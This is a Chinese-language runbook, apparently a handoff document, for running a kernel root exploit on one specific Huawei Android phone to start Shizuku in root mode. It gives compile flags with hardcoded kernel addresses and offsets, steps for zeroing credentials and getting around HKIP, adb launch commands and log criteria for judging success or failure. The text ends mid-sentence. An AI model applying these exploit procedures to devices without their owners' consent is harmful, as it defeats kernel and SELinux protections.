# RUNBOOK：Shizuku Route A 真机执行（exploit root → 以 uid 0 + shell 域启动 Shizuku starter）

> **状态（2026-12-26）**：离线分析、QEMU 预演（`RESULT: PASS`）完成；**真机已执行成功**
> （2026-12-26 18:47:59 启动，18:52:57 到达 starter/B_PROOF；用户豁免独立审查并授权真机写操作，
> 执行记录见 §9）。
> 本手册供接手者在获得用户明确授权后，在真机 `HJS5T18A24021273` 上执行 Route A。
> 完整依据与证据见 `work/diag/shizuku/REPORT-ROUTE-A.md`；本手册只写“真机怎么做/怎么判/怎么停”。
>
> **2026-12-29 增补（sha 基线）**：本手册 §1 pin 的 `cb503baf…`（1,353,192 B）**本轮未能逐字节复现**
> （构建用 `-g`，DWARF 嵌入构建目录 `comp_dir` 与行号 ⇒ 跨目录/跨源码不可逐字节比较；
> git HEAD 原始源码在两个不同目录重编得 `1895f82f…`/`8c2edfd5…`），且 `build/ghostlock-dev-routeA`
> 已被 2026-12-29 的重编覆盖为 `1508b52f…`（1,353,200 B；`build/` 为 gitignore 生成物）。
> 若要按本手册再执行一次，请先 `bash work/diag/shizuku/rebuild-device.sh` 并把预检副本的
> `EXPECTED_GL_SHA` 换成**实际** sha。sink-lock 修复已在 2026-12-29 的 Route A + A2 合并运行中
> 完成真机复验（`handoff/RUNBOOK-SHIZUKU-ROUTE-A-PERM.md` §8、`notes/EVIDENCE.md` §九·三十九）。
>
> **一句话目标**：用 GhostLock exploit 拿到 uid 0 后，**保留 B 的 `u:r:shell:s0`**，原地清零
> `uid/gid/sgid/euid/egid/fsuid`（保留 `fsgid=2000`），清 `task->pid+tgid` 绕 HKIP，然后由 B
> `clone(CLONE_VM)` 派生子进程 `execve` 真实 `libshizuku.so`（`--apk=<base.apk>`）；starter 以
> uid 0 + shell 域 fork+exec `/system/bin/app_process` 启动 `ShizukuService`，server 以 root 模式运行
> 并把 binder 交给 Shizuku app。

---

## 0. 授权与前置门（未满足任一不得动手）

1. **用户明确授权**真机写操作：清旧 marker/日志、`adb reboot`、push、塑形、启动 gl。
   本次交接前设备只做过只读探测；设备当前仍有 2026-12-19 的旧 `.gl-boot-once`（见 §2）。
2. **项目纪律**：R8/R9 均要求“新修复经两名独立审查 ACCEPT 后才上真机”。Route A 的改动
   （4 字节对齐 zero8、cred oracle + 三笔清零、CLONE_VM+pid=0+execve 钩子、路径解析/日志、
   判定口径）目前只有离线分析 + QEMU 预演，**尚未经独立审查**。建议先按 §6 清单完成两名审查员
   ACCEPT，再执行本手册；若用户明确豁免审查，请在执行记录中写明。
3. 设备：USB adb 在线（serial `HJS5T18A24021273`），Android 10 / SDK 29，user build，
   SELinux **Enforcing**，无 su，shell uid=2000。
4. 同一时间只跑一个真机 run；不要同时跑 QEMU（host 4 核/内存紧张）。
5. 设备写仅限 `/data/local/tmp`；**不 remount / 不刷机 / 不改系统分区**；保留旧日志；
   一次 run 一次 fresh boot；成功即停；panic/失败不自动重试（仅 R9 supervisor 对白名单 pre-walk
   exit 42 在同 boot 自动重试 ≤3 次）。
6. 失败/panic 后不自动重跑；任何重跑都必须重新获得用户许可并清 marker + fresh boot。

---

## 1. 交付物与校验

| 项 | 值 |
|---|---|
| 设备二进制 | `work/diag/shizuku/build/ghostlock-dev-routeA` |
| sha256 | `cb503baf947d1114a2169b93f371b5bc501f3bf13cc476c76b91a9244693741e`（2026-12-27 sink-lock 修复后；旧版 `17670ab5…` 已在真机成功但 ~15 分钟后 panic，见 §8/REPORT §8） |
| 大小 | 1,353,192 B |
| QEMU 预演 | `work/diag/shizuku/logs/routeA-qemu-r4.log`（sink-lock 修复后，`check-routeA-log.py` → **RESULT: PASS**，0 panic/0 ABORT/0 PAIR-REUSE） |
| 分析报告 | `work/diag/shizuku/REPORT-ROUTE-A.md` |
| 重建脚本 | `work/diag/shizuku/rebuild-device.sh`（QEMU 侧 `rebuild-qemu.sh` + `build-initramfs.sh`） |
| 源码副本 | `work/diag/shizuku/tools/ghostlock.c`、`work/diag/shizuku/src/glstage.c`、`work/diag/shizuku/include/glstage.h`、`work/diag/shizuku/tools/ksnitch.c`（`exploit/` 未改动） |
| git 状态 | `work/diag/shizuku/` 的源码/脚本/报告/`dummy.apk`/`logs/*.log` 入库；`build/`、`initramfs/`（ELF/大件生成物）由 `.gitignore` 排除，按 `rebuild-*.sh` 重建 |

**重建命令（2026-12-26 验证逐字节一致；2026-12-27 sink-lock 版重编仍逐字节一致）**：

```bash
cd /home/fangqiyu/projects/mate20-root/work/diag/shizuku
bash rebuild-device.sh   # 等价于下面的完整命令；产物在 build/（不入库）
# 或用完整命令：
CC=/home/fangqiyu/projects/mate20-root/toolchain/aarch64--glibc--stable-2020.02-2/bin/aarch64-linux-gcc
$CC -O2 -g -Wall -Wextra -static -Iinclude -Wno-unused-parameter -Wno-sign-compare \
  -DGL_R9_SUPERVISOR -DGL_R7_TPL_CAPTURE=1 -DGL_R6_CAPTURE_PREP=1 -DKS_THREADS=1024 \
  -DGL_CARRIER_MCAST=1 -DGL_DEVICE_BUILD=1 -DGL_WAITER_OFF=0x58 -DGL_CARRIER_LEN=0x108 \
  -DGL_HKIP_PID_ZERO_COLLAT=1 -DGL_DEVICE_CLEANUP=1 -DGL_OFF_MM_TOTAL_VM=0xC8 \
  -DKS_SCAN=32768 -DGL_NO_SHRINK=1 -DGL_MIN_SLOT=0 -DGL_CHAIN_CRED=1 -DGL_CHAIN_PROBE=1 \
  -DGL_FIXED_GEOM=1 -DGL_FIXED_OBJS=36 -DGL_FIXED_OBJ_SIZE=896 -DGL_FORCE_UNIX_SPRAY=1 \
  -DSPRAY_BYTES=32448 -DGL_SPRAY_ORDER3=1 -DGL_HDR=0 -DSPRAY_BURST_MAX=4096 -DSPRAY_SOCKS=512 \
  -DGL_CAPTURE_OWNER=1 -DGL_SCHED_CAPTURE=1 -DKS_PILE_MIN_X=8 -DKS_PILE_ATTEMPTS=10 \
  -DGL_NO_KALLSYMS=1 -DGL_KS_WAIT_MS=3600000 \
  -DGL_LINK_RT_SCHED_CLASS=0xffffff800a35b430 -DGL_LINK_RANDOM_TABLE=0xffffff800b662220 \
  -DGL_LINK_INIT_CRED=0xffffff800b3d4060 -DGL_LINK_EMPTY_ZERO_PAGE=0xffffff800b873000 \
  -DGL_LINK_HKIP_UID_ROOT_BITS=0xffffff800ba71000 -DGL_LINK_HKIP_GID_ROOT_BITS=0xffffff800ba72000 \
  -DGL_OFF_REAL_CRED=0x7a8 -DGL_OFF_CRED=0x7b0 -DGL_OFF_MM_OWNER=0x328 \
  -DGL_TASK_HKIP_INDEX_OFF=0x5f8 \
  -DGL_CHAIN_ROUTE_A=1 -DGL_SHIZUKU_STARTER=1 \
  tools/ghostlock.c src/glstage.c -o build/ghostlock-dev-routeA -pthread
sha256sum build/ghostlock-dev-routeA   # 期望 cb503baf…
```

设备端 helper（沿用 RUNBOOK-R9，hash 已核对与 `work/tmp/` 一致）：

| 文件（`work/tmp/`） | sha256 |
|---|---|
| `waiterprecheck` | `383b4c4630ba5a4785ee1ea3cdfbdb9390aced389f0f2f47e77199d88c60a33f` |
| `streamtest` | `4acf4f0bc64bcd6723c7806cbcf6afe90d42d7264e3267b645f91bf3cd734bdf` |
| `memhold` | `e2a28d82151008e27b7b1fe785bd7d0909d267a27893e79c870a4a065eefa6ec` |
| `r6fill` | `864af88668094a40d3162f9b1ca3472bbd832b295d693b07a83dba715ad220d7` |
| `opathtest` | `555a7ec3126cc9d07f88e1ad679f410a8b56c169e0ebe214dec78fb31ec69a90` |

> `scripts/r6-device-precheck.py` 的 `EXPECTED_GL_SHA` 仍锁 R9 的 `c77b8ce2…`，直接跑会因 gl sha
> 一项 FAIL。不要改 tracked 脚本；在 `work/tmp/` 复制一份改常量即可（见 §4.3）。

---

## 2. 设备当前快照（2026-12-26 只读探测，执行前请复核）

- serial `HJS5T18A24021273`，USB adb，Android 10 / SDK 29，`HMA-AL00`。
- `getenforce = Enforcing`；shell `uid=2000 gid=2000`，`CapEff=0 CapBnd=0xc0`。
- 当前 `boot_id = 1cadf9e5-19ef-4b31-8250-96f772d5b6c8`（uptime 较长；不是 fresh boot）。
- Shizuku 13.6.0：`pm path moe.shizuku.privileged.api` →
  `package:/data/app/moe.shizuku.privileged.api-1E52mC16aRdXBkLERgYE0g==/base.apk`。
- starter：`/data/app/moe.shizuku.privileged.api-1E52mC16aRdXBkLERgYE0g==/lib/arm64/libshizuku.so`
  （`0755 system:system`，sha256 `523d9eee3cafcfaf1eb9f009945cfb886067ae741e82f4d9109aaf00925dbad9`）。
- `base.apk` `0644 system:system`；`/data/app` `0771 system:system`；app 目录 `0775`。
- 当前**无** `shizuku_server` / `gl` 进程。
- `/data/local/tmp` 现状（重要）：
  - `.gl-boot-once` 存在（`-rw------- shell shell 1 2026-12-19 20:53`）→ **执行前必须清掉**，否则 gl 在
    chain 前 `REFUSE: a credential swap was already attempted in this boot` 并 park。
  - `/data/local/tmp/gl` 仍是 R9 二进制 `c77b8ce2…` → push 时会被替换。
  - `proof-uid0.txt`、`gl-shizuku.log` 不存在。
  - `/tmp` 不存在（B 的 proof 会落到 `/data/local/tmp/proof-uid0.txt`，path#2）。
- 旧日志（`gl-full-r8.log`/`gl-full-r9.log` 等）保留作证据，不要删。

---

## 3. 与 RUNBOOK-R9 的关键差异（执行者必读）

1. **二进制**：`ghostlock-dev-routeA`（`cb503baf…`，含 sink-lock 修复；旧版 `17670ab5…`），不是 R9 的 `ghostlock-dev-unix-null`（`c77b8ce2…`）。
   仍带 R9 supervisor（`[r9]` 行、白名单 42 重试、心跳）。
2. **链的差异**：`write2/3` 被替换为：
   - 一次 boot_id oracle 读 `task->cred`：日志 `[route-a] oracle task->cred rc=0 boot_id=... cred=0x...`
   - 三笔 `gl_write_zero8`：`C+4`(uid,gid)、`C+16`(sgid,euid)、`C+24`(egid,fsuid)：
     `[route-a] cred zero8 uid+gid=0 sgid+euid=0 egid+fsuid=0 (cred=0x...)`
   - **不会**出现 `write2/3 rc=0/0`；`HKIP-PID0-VERIFY PASS` 仍会出现。
   - pair 预算：probe 10、write1 0、pid oracle 6、pid zero8 1、cred oracle 2、zero8 3/4/5、cleanup 9；
     7/8 空闲。无 pair reuse。
3. **路径解析**：gl 启动时（任何 fork/groom 之前）解析 apk/starter：
   - 若环境有 `GL_STARTER_APK` / `GL_STARTER_BIN` 则直接用；
   - 否则 `popen("pm path moe.shizuku.privileged.api")` + 推导 `<dirname(apk)>/lib/arm64/libshizuku.so`；
   - 创建 `/data/local/tmp/gl-shizuku.log`（`0666`，`O_TRUNC`）；
   - 日志：`[shizuku] resolve: apk=... (R_OK=0) bin=... (X_OK=0) log=/data/local/tmp/gl-shizuku.log (ok=1)`。
   建议 host 预解析后经 env 传入（见 §4.6），避免 gl 内 popen 在 groom 前多 fork 一次。
4. **B 的 spawn**：B 写 proof 后（`MARK_UID0` 等）用 `clone(CLONE_VM|SIGCHLD)` 派生 child，
   child 裸 syscall 恢复信号掩码、`setsid`、stdio 切到 `gl-shizuku.log`、`execve(starter,{starter,--apk=apk},environ)`；
   B 用 `wait4(WNOHANG)` 回收 starter（最多 10 s）后永久 park。
   - host 捕获的 gl 日志（B 的 stdout）会出现：
     `[shizuku] B: spawning starter bin=... apk=... log=...`、
     `[shizuku] B: cloned child pid=...`、
     `[shizuku] B: starter reaped status=0 exited=1 code=0 signaled=0 sig=0 stage=2 exec_errno=0`。
   - **starter 自己的输出**（`info:` 行）写到 `/data/local/tmp/gl-shizuku.log`，不在 host 实时捕获的
     gl 日志里；成功后只读 `cat` 该文件确认（§5.1）。
   - server（app_process）stdio 被 starter 重定向到 `/dev/null`；server 状态用 `ps`/`/proc`/logcat 看。
5. **B 的 child status**（设备预期）：
   `Uid: 0 0 2000 0`（suid 仍 2000）、`Gid: 0 0 0 2000`（fsgid 仍 2000）、
   `CapEff: 0000000000000000`、`CapBnd: 00000000000000c0`。
   （QEMU 里 CapBnd 是满位，设备是 `0xc0`；这是预期差异。）
6. **exec 后 starter/server**：`uid/euid/fsuid=0`，`gid/egid/sgid/fsgid=0`，SID 仍 `u:r:shell:s0`，
   `CapPrm/CapEff=0xc0`（仅 SETUID/SETGID，来自 shell CapBnd）、`CapBnd=0xc0`；详见 REPORT §5。
7. **成功判据**：见 §5；不要用 R9 的 `write2/3 rc=0/0` 判定。

---

## 4. 执行步骤（每一步成功后再走下一步）

### 4.0 只读预检（不写设备）

```bash
cd /home/fangqiyu/projects/mate20-root
S=HJS5T18A24021273
adb -s $S devices
adb -s $S shell 'id; getenforce; cat /proc/sys/kernel/random/boot_id; \
  pm path moe.shizuku.privileged.api; \
  ls -l /data/app/moe.shizuku.privileged.api-1E52mC16aRdXBkLERgYE0g==/lib/arm64/libshizuku.so; \
  sha256sum /data/app/moe.shizuku.privileged.api-1E52mC16aRdXBkLERgYE0g==/lib/arm64/libshizuku.so; \
  ls -l /data/local/tmp/.gl-boot-once /data/local/tmp/proof-uid0.txt /data/local/tmp/gl-shizuku.log 2>&1; \
  ps -A | grep -E "shizuku_server|moe.shizuku| gl$"'
sha256sum work/diag/shizuku/build/ghostlock-dev-routeA
```

期望：Enforcing；libshizuku.so sha `523d9eee…`；无 `shizuku_server`/旧 gl 进程；
本地 gl sha `cb503baf…`。若路径变化（Shizuku 升级/重装），记录新 apk/starter 路径与 sha 再继续。

### 4.1 清理旧状态 + fresh boot（需要用户授权；设备写）

```bash
adb -s $S shell 'rm -f /data/local/tmp/.gl-boot-once /tmp/.gl-boot-once \
  /data/local/tmp/proof-uid0.txt /data/local/tmp/gl-shizuku.log \
  /data/local/tmp/gl-full-routea.log'
adb -s $S reboot
# 等待 sys.boot_completed=1（adb wait-for-device + getprop）
adb -s $S wait-for-device
until [ "$(adb -s $S shell getprop sys.boot_completed 2>/dev/null | tr -d '\r')" = "1" ]; do sleep 2; done
adb -s $S shell 'cat /proc/sys/kernel/random/boot_id; cat /proc/uptime; getprop sys.boot.reason; getprop sys.resettype'
adb -s $S shell 'am kill-all'
```

记录新 `boot_id`/`uptime`/`boot.reason`/`resettype`（执行记录用）。等 `free_p` 稳定；
目标先落在 `[320000,390000]`、`cma<=8192`、`hh=0`（与 R8/R9 相同）。

### 4.2 push 二进制（每次 boot 后重推，核对 sha）

```bash
for f in waiterprecheck streamtest memhold r6fill opathtest; do
  adb -s $S push work/tmp/$f /data/local/tmp/$f
done
adb -s $S push work/diag/shizuku/build/ghostlock-dev-routeA /data/local/tmp/gl
adb -s $S shell 'chmod 755 /data/local/tmp/{gl,waiterprecheck,streamtest,memhold,r6fill,opathtest};
  sha256sum /data/local/tmp/{gl,waiterprecheck,streamtest,memhold,r6fill,opathtest}'
```

期望：
- gl `cb503baf947d1114a2169b93f371b5bc501f3bf13cc476c76b91a9244693741e`
- waiterprecheck `383b4c46…`、streamtest `4acf4f0b…`、memhold `e2a28d82…`、
  r6fill `864af886…`、opathtest `555a7ec3…`

### 4.3 只读能力预检 / 塑形 / 最终 precheck（同 RUNBOOK-R8 §0.2–0.4、RUNBOOK-R9 §0）

```bash
# 只读能力预检（写 /data/local/tmp 日志）
adb -s $S shell '/data/local/tmp/opathtest'          # 期望 same=1 uid=2000
adb -s $S shell '/data/local/tmp/streamtest > /data/local/tmp/streamtest-r6.log 2>&1; cat /data/local/tmp/streamtest-r6.log'
adb -s $S shell '/data/local/tmp/waiterprecheck > /data/local/tmp/waiterprecheck-r8.log 2>&1; cat /data/local/tmp/waiterprecheck-r8.log'
# 期望 affinity_sel: main_cpu=2 waiter_cpu=5 park_cpu=4 exact；RLIMIT_NICE 40/40

# 塑形（按 R9：free_p > 390000 先 r6fill 370000；然后 memhold 160000）
# 若 free_p > 390000：
#   adb -s $S shell 'setsid /data/local/tmp/r6fill 370000 >/data/local/tmp/r6fill-r6.log 2>&1 & echo R6FILL_LAUNCHED'
# 轮询 r6fill-r6.log 的 "R6FILL pid=... free≈370000"，确认 pid 存活、oom=-1000、VmRSS>=4*held-4096
adb -s $S shell 'setsid /data/local/tmp/memhold 160000 >/data/local/tmp/memhold-r6.log 2>&1 & echo MH_LAUNCHED'
# 轮询 memhold-r6.log 的 "MEMHOLD pid=<N> free=... target=160000 held=..."，记下 MH=<N>
# 确认：kill -0 $MH、oom_score_adj=-1000、VmRSS>=4*held-4096
```

**最终 precheck**（因 `EXPECTED_GL_SHA` 仍锁 R9，用 `work/tmp/` 临时副本改常量，不动 tracked 脚本）：

```bash
cp scripts/r6-device-precheck.py work/tmp/r6-device-precheck-routea.py
sed -i 's/c77b8ce23e4457faedf7a57cef5e438bc7e06893e7dd3d10eebbbd5e93c246e7/cb503baf947d1114a2169b93f371b5bc501f3bf13cc476c76b91a9244693741e/' \
  work/tmp/r6-device-precheck-routea.py
python3 work/tmp/r6-device-precheck-routea.py | tee work/tmp/routea-precheck-final.out
```

必须 `RESULT: PASS`；关键门：zone DMA free∈[130000,210000]、cma<=8192、hh==0、F4k=0、
mm_struct 36/8、affinity_sel exact、gl sha=`cb503baf…`、waiterprecheck sha=`383b4c46…`、
无 `.gl-boot-once`/proof/残留进程。**不满足 → 停，不启动 gl。**

### 4.4 启动 host 实时捕获 + READY 握手

```bash
timeout 8 adb -s $S shell 'rm -f /data/local/tmp/gl-full-routea.log; : > /data/local/tmp/gl-full-routea.log; ls -l /data/local/tmp/gl-full-routea.log'
python3 scripts/device-capture.py $S \
  /data/local/tmp/gl-full-routea.log \
  work/logs/dev-routea-full-1.raw \
  work/logs/dev-routea-full-1.log \
  --timeout 14400 \
  > work/logs/dev-routea-full-1.capture.out 2>&1 &
echo "CAPTURE_PID=$!"
sleep 1
timeout 8 adb -s $S shell 'echo "[host] CAPTURE-READY $(date +%s)" >> /data/local/tmp/gl-full-routea.log'
for i in $(seq 1 50); do grep -aq "CAPTURE-READY" work/logs/dev-routea-full-1.raw && break; sleep 0.1; done
head -1 work/logs/dev-routea-full-1.raw | grep -q "CAPTURE-READY" && echo READY_OK || echo READY_MISSING
```

`READY_MISSING` ⇒ 不启动 gl。

### 4.5 启动前最后只读复核

```bash
timeout 8 adb -s $S shell "kill -0 $MH && echo MH_ALIVE; grep VmRSS /proc/$MH/status; \
  grep -m1 'pages free' /proc/zoneinfo; grep -m1 nr_free_cma /proc/zoneinfo; \
  grep -m1 nr_highatomic /proc/zoneinfo; cat /proc/uptime"
# 要求 MH_ALIVE、free_p∈[130000,210000]、cma<=8192、hh=0
```

### 4.6 启动 gl（运行期最后一条设备命令；之后只看 host 日志）

推荐由 host 预解析 apk/starter 并经 env 传入（避免 gl 内 popen 在 groom 前多 fork 一次）：

```bash
APK=$(adb -s $S shell pm path moe.shizuku.privileged.api | tr -d '\r' | sed -n 's/^package://p')
BIN="${APK%/*}/lib/arm64/libshizuku.so"
echo "APK=$APK"; echo "BIN=$BIN"
# 期望 APK=/data/app/moe.shizuku.privileged.api-1E52mC16aRdXBkLERgYE0g==/base.apk
#      BIN=.../lib/arm64/libshizuku.so
date -Is
timeout 8 adb -s $S shell "cd /data/local/tmp || exit 1; \
  GL_STARTER_APK='$APK' GL_STARTER_BIN='$BIN' \
  setsid ./gl 0xffffffc000000000 0xffffffc080000000 </dev/null >>/data/local/tmp/gl-full-routea.log 2>&1 & echo LAUNCHED"
echo "LAUNCH_RC=$?"
date -Is
sleep 3; tail -20 work/logs/dev-routea-full-1.log
```

- 若不想传 env，也可直接 `setsid ./gl 0xffffffc000000000 0xffffffc080000000`（gl 会自己 `pm path`）；
  两种方式都应看到 `[shizuku] resolve: apk=... (R_OK=0) bin=... (X_OK=0) log=/data/local/tmp/gl-shizuku.log (ok=1)`。
- **之后到结果判定前不发任何 adb 命令**；只看 host 日志（`work/logs/dev-routea-full-1.log`）。
- 正常耗时参考 R9：塑形后约 4–5 分钟到 `B_PROOF_MARKER`；Route A 之后秒级出现 starter 相关行。
- R9 supervisor：若 pre-walk 失败 exit 42，会自动重试 ≤3 次（日志 `[r9] attempt n/3 exit=42 -> retry`），
  等待即可；post-walk 失败/挂起表现为 `[r9] WALK-STARTED-ABORT ... -> park` 或只剩 60s heartbeat。

---

## 5. 结果判定

### 5.1 成功（host 日志 `work/logs/dev-routea-full-1.log` 同时出现）

R9/R8 既有门：
- `[r9] attempt 1/3 pid=... pgid_ok=1`、`[r9] attempt 1/3 child nice=0`
- `[gl] host-cpus: count=8 ...`
- `MM_LEAKED=...`、`r6-post: ... guard=ok`、`r6 stream: mode=dgram_tpl ... valid=1`
- 多次 `[gl] waiter-armed: ... guard=ok` 与 `[gl] sched_setattr(tid ...)=0 ... guard=ok`
- `WRITE-LANDED`、`SLIDE-CHAIN slide=... 2MB_aligned=1`
- `HKIP-PID0-VERIFY: pid bytes 00000000 rc=0 -> PASS`

Route A 新增门：
- `[route-a] oracle task->cred rc=0 boot_id=... cred=0x...`
- `[route-a] cred zero8 uid+gid=0 sgid+euid=0 egid+fsuid=0 (cred=0x...)`
- `[gl] B_PROOF_MARKER stage=1 uid=0 euid=0 gate_fd=... gate_errno=...`
- B 自己的 `[proof]` 行（写入 gl 日志）：`[proof] hkip-gate open(/proc/self/stat)=... getuid=0 euid=0`
  （`gate_fd>=0`）、`[proof] open /data/local/tmp/proof-uid0.txt -> ... errno=0`、
  `[proof] wrote path#2 (uid=0)`（设备上 `/tmp` 不存在、`/` 只读，所以命中 path#2）；
  以及 `[gl] PROOF: MARK_UID0 uid=0 euid=0 pid=...`
- `[gl] child status: Uid: 0 0 2000 0`、`Gid: 0 0 0 2000`、
  `CapInh/Prm/Eff: 0000000000000000`、`CapBnd: 00000000000000c0`
- `[shizuku] B: spawning starter bin=... apk=... log=/data/local/tmp/gl-shizuku.log`
- `[shizuku] B: cloned child pid=...`
- `[shizuku] B: starter reaped status=0 exited=1 code=0 signaled=0 sig=0 stage=2 exec_errno=0`
- `CLEANUP(bootid-restore): boot_id data -> ... rc=0; parking for ever`

且 host 日志中 **没有**：`ABORT-*`（R9 白名单 42 重试期间的 `ABORT-*` 按 RUNBOOK-R9 处理）、
`PAIR-REUSE`、`CHAIN-FAIL`、`Kernel panic`、`Unable to handle`、`BUG:`、
`UID root escalation!`、`GID root escalation!`。

**成功即停**：只停 host capture（`kill $CAPTURE_PID` 或等其结束），**不要** kill supervisor/attempt/B/
starter/server，**不要** reboot，**不要**清 `.gl-boot-once`，**不要**同 boot 重跑。

成功后做只读取证（不改状态、不 kill）：

```bash
# 1) starter 自己的输出（info: 行）
adb -s $S shell 'cat /data/local/tmp/gl-shizuku.log'
# 期望包含（顺序可能略有 cgroup/mount 提示）：
#   info: starter begin
#   info: killing old process...
#   info: use apk path from argv
#   info: apk path is /data/app/moe.shizuku.privileged.api-.../base.apk
#   info: starting server...
#   info: shizuku_server pid is <N>
#   info: shizuku_starter exit with 0
# 允许出现（非致命）：info: switching mount namespace to init...
#   info: switch cgroup succeeded... 或 warn: can't switch cgroup
# 不应出现：fatal: ... / info: selinux_check_access ... : -1

# 2) 进程与权限（pidof 不可用时用 ps -A | grep shizuku_server 取第 2 列）
adb -s $S shell 'ps -A | grep -E "shizuku_server|moe.shizuku"; \
  PID=$(pidof shizuku_server 2>/dev/null | tr -d "\r"); echo SERVER_PID=$PID; \
  [ -n "$PID" ] && grep -E "^(Name|Uid|Gid|CapInh|CapPrm|CapEff|CapBnd):" /proc/$PID/status'

# 3) 文件/安全状态/boot_id
adb -s $S shell 'ls -l /data/local/tmp/proof-uid0.txt /data/local/tmp/gl-shizuku.log \
  /data/local/tmp/.gl-boot-once; getenforce; cat /proc/sys/kernel/random/boot_id'

# 4) logcat（Shizuku 启动与 binder 发送）
adb -s $S shell 'logcat -d -s Shizuku | tail -60'
adb -s $S shell 'logcat -d | grep -i -E "shizuku_server|rikka.shizuku|send binder" | tail -40'
adb -s $S shell 'logcat -b events -d | grep -i avc | tail -20'
```

成功证据（全部满足才算真机确认）：
- 上述 host 日志 Route A 门齐全，无 panic/ABORT/PAIR-REUSE/CHAIN-FAIL；
- `gl-shizuku.log` 出现 `info: shizuku_server pid is <N>` 与 `info: shizuku_starter exit with 0`；
- `ps -A` 有 `shizuku_server` 进程且 `/proc/<N>/status` 显示 `Uid: 0 0 0 0`、`Gid: 0 0 0 0`、
  `CapEff: 00000000000000c0`（若为 `0` 也可接受）、`CapBnd: 00000000000000c0`；
- `getenforce` 仍 `Enforcing`，`boot_id` 未变；
- logcat 出现 Shizuku server 启动/发送 binder 相关日志（tag `Shizuku`/`Service`），且
  Shizuku app 进程（`moe.shizuku.privileged.api`）被拉起；
- 无 `avc: denied` 涉及 `shell`/`shizuku_server`/`apk_data_file`/`zygote_exec` 的关键拒绝。
- （可选，人工）打开 Shizuku app 应显示 root 模式（`getUid()` 返回 0）。

### 5.2 失败模式映射（先看 host 日志，再看只读证据）

| 现象 | 含义 / 处理 |
|---|---|
| `[gl] REFUSE: a credential swap was already attempted in this boot` | 旧 `.gl-boot-once` 未清；按 §4.1 清 marker + fresh boot 重来（需授权） |
| `[route-a] bad cred pointer ... -> parking` | cred oracle 读到的 C 非法；链已安全 park，未写 cred；查 `[route-a] oracle` 行与 `HKIP-PID0-VERIFY` |
| `[route-a] zero writes failed -> parking` / `CHAIN-FAIL` | 某笔 zero8 未确认；查对应 walk 的 `waiter-armed/sched_setattr` 行 |
| `[shizuku] B: no starter paths -> parking` | 路径解析失败；查 `[shizuku] resolve` 行 / `GL_STARTER_APK/BIN` / `pm path` |
| `[shizuku] B: starter reaped ... code=6` | starter 报 uid 非 0/2000（getuid()!=0）；检查 cred 写入是否生效 |
| `... code=7` | starter 的 `access(apk,R_OK)` 失败（apk 路径/权限）；查 `gl-shizuku.log` 的 `fatal: can't access manager` |
| `... code=10` | `selinux_check_access(untrusted_app→shell, binder, call/transfer)` 失败；查 `gl-shizuku.log` 的 `info: selinux_check_access ...: -1` 与 avc |
| `... code=9` | starter 发现旧 `shizuku_server` 且 kill 失败；执行前确保无旧 server |
| `... signaled=1 sig=9` 且内核日志 `UID root escalation!`/`GID root escalation!` | HKIP 在子进程 exec/cred 检查时 SIGKILL（`hkip_init_task` 的 HHEE 置位未生效，残余风险 #1）；保留日志分析，不重试 |
| `... exec_errno=13`（EACCES）/ `2`（ENOENT）/ `8`（ENOEXEC） | `execve(starter)` 被拒；查路径、`gl-shizuku.log`、logcat avc |
| `[shizuku] B: starter still running after 10s` | starter 未在 10 s 内退出（可能卡在 exec 前/内）；看 `gl-shizuku.log`、ps、logcat；B 仍 park |
| `info: shizuku_server pid is N` 但 `ps` 无 `shizuku_server` | `app_process` 启动后退出；查 `logcat -d | grep -iE "app_process|art|shizuku|fatal"`（残余风险 #3） |
| `[r9] attempt n/3 exit=42 -> retry` | R9 白名单 pre-walk 重试，等待 supervisor；≤3 次 |
| `[r9] WALK-STARTED-ABORT ... -> park` / 只剩 heartbeat | post-walk 失败/挂起；按 RUNBOOK-R9 视为 stuck，停止观察、不 kill、不重试 |
| `Kernel panic` / 设备重启 | 立即停止；记录 boot_id/uptime/boot.reason/resettype/history、host 日志最后行（是否已有 `waiter-armed`/`sched_setattr`/`[route-a]`）、设备日志；不自动重试 |

### 5.3 失败/清理（仅在用户明确要求时）

- 失败后先保留现场与日志；按 RUNBOOK-R9 §4 清理（`kill -9 <supervisor_pid>`、
  `kill -9 -<attempt_pid>` 整组、检查残留进程与 marker）。
- 不要在失败后直接同 boot 重跑；重跑需清 marker + fresh boot + 重新预检（并再次获得用户许可）。
- 任何重跑都要重新评估是否先修问题/先做独立审查。

---

## 6. 待独立审查清单（Route A 相对 R9 的改动）

在按项目纪律执行两名独立审查时，重点核对：

1. `work/diag/shizuku/src/glstage.c`：`gl_write_zero8` 从 8 字节对齐放宽到 4 字节对齐；
   rb_erase Case 1 在 `C+4`（`parent=C-4`）的读 `C+12`/写 `C+4` 语义、`rb_next`/颜色位/无 rebalance。
2. `work/diag/shizuku/tools/ghostlock.c`：`GL_CHAIN_ROUTE_A` 块（cred oracle pair 2、三笔 zero8 pair 3/4/5、
   指针 sanity 检查、失败 `gl_park_safe`）与 pair 预算（9/11，7/8 空闲）。
3. `shizuku_resolve_paths` / `shizuku_publish_paths`（groom 前 popen 或 env 预解析；`fchmod 0666` log）。
4. `shizuku_spawn_from_B` / `shizuku_clone_vm` / `shizuku_child_main`：
   - `clone(CLONE_VM|SIGCHLD)` 静态栈；子进程返回点 `mov sp,x1; br x9`；
   - 裸 syscall 序列（rt_sigprocmask 解除 B 的全屏蔽、setsid、fd 重定向/关闭 3..255、execve）；
   - B 的 `wait4(WNOHANG)` 10s 超时后仍 park、不 exit/exec；
   - `environ` 传递（adb shell 的 `BOOTCLASSPATH/ANDROID_ROOT/ANDROID_DATA/...`）。
5. 判定口径（§5）与 `gl_proof_signal` 的 proof 路径补齐 `/data/local/tmp/proof-uid0.txt`。
6. 残余风险（见 §7）。
7. **2026-12-27 sink-lock 修复（`gl_waiter_park`/`walk_done`，见 §8）**：
   - main 在 `sched_setattr(W)` 返回后立刻 `walk_done=1`，且 `gl_park_waiter()` 也置位 → W 必被释放；
   - W 仅在 `cmp_done==1 && o_started` 时调 `FUTEX_LOCK_PI(g_target[k])`（O 阻塞于 inner、inner
     owner W → 必 -EDEADLK 并 `remove_waiter` 清 `W->pi_blocked_on=NULL`），不改变目标 futex 字
     的最终语义、不新增 pair、不触碰内核其他状态；
   - carrier 之后到 sink-lock 前 W 只 `yield` 自旋，无任何 syscall/printf；
   - `gl_owner` 全屏蔽信号（纵深防御）；gl_waiter 原有全屏蔽保留；
   - QEMU 复验 `routeA-qemu-r4.log` PASS（9×`sink-lock=-1 e=35`）。

---

## 7. 残余风险与备选（来自 REPORT §5）

1. **HHEE `hkip_hvc4` SET_BIT** 对 B 派生的 uid0 子进程生效（QEMU 走软件 bit 路径，设备走 `hvc #0`；
